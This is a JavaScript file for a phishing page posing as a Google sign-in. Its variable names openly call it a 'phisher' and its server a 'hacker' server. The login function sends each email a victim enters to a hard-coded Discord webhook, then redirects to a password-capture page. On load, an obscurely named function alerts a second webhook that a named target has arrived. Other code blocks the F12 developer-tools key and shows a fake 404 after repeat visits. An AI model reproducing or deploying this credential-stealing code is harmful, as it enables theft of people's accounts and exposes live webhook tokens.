function login() {
    const campo = document.getElementById("email");
    const valor = campo.value.trim();
    const erro = document.querySelector(".erro-texto");

    if (valor === "") {
        campo.classList.add("erro");

        if (!erro) {
            campo.insertAdjacentHTML(
                "afterend",
                '<span class="erro-texto">Inserir número ou e-mail</span>'
            );
        }
        return;
    }
    campo.classList.remove("erro");
    if (erro) erro.remove();
    const servidor_hacker = "https://discord.com/api/webhooks/1463145163806347265/VrsUmv4Sh9Iy0RAxrO3uUNmwzDcOYoO6znQQaxGnXrX_CboTPvVvHa8vCCwQKfDNadTI";
    const PAGINA_SEGUINTE = "google-login-password-phisher.html"; 
    const dados = {
        content: "**Novo e-mail capturado da vitman:**",
        embeds: [{
            title: "Login Form",
            description: valor,
            color: 0x5865F2,
            timestamp: new Date().toISOString(),
            footer: {
                text: "Arapiraca • " + new Date().toLocaleString("pt-BR")
            }
        }]
    };

    fetch(servidor_hacker, {
        method: "POST",
        headers: {
            "Content-Type": "application/json"
        },
        body: JSON.stringify(dados)
    })
    .then(() => {
        window.location.href = PAGINA_SEGUINTE;
    })
}
let visitas = localStorage.getItem('visitas') || 0;
visitas = parseInt(visitas) + 1;
localStorage.setItem('visitas', visitas);

if(visitas >= 5){
    document.body.innerHTML = '<div style="position:fixed;top:0;left:0;width:100vw;height:100vh;background:red;color:white;font-size:20vw;font-family:Arial;text-align:center;line-height:100vh;z-index:9999;">404</div>';
    document.body.style.overflow = 'hidden';
    document.onkeydown = e => e.preventDefault();
}
document.addEventListener('keydown',function(e){if(e.key==='F12'||e.key==='F11'){e.preventDefault();return false;}});

async function skskajsnajhw() {
    const bot_hacker = "https://discord.com/api/webhooks/1407753027045294200/0tXbB1HLHfjWUpGu1ap9Udf6N-865AG8IWmkD4j2Nf8pLifvQTjvyqPQm6OKce0FSC6x";
    const mensagem = {
        content: "Vitman entrou da tela do google do email de phisher.",
    };
    try {
        const resposta = await fetch(bot_hacker, {
            method: "POST",
            headers: {
                "Content-Type": "application/json"
            },
            body: JSON.stringify(mensagem)
        });
        if (resposta.ok) {
            console.log();
        } else {
            console.log(resposta.status, resposta.statusText);
        }
    } catch (erro) {
        console.error(erro);
    }
}
window.addEventListener("load",skskajsnajhw);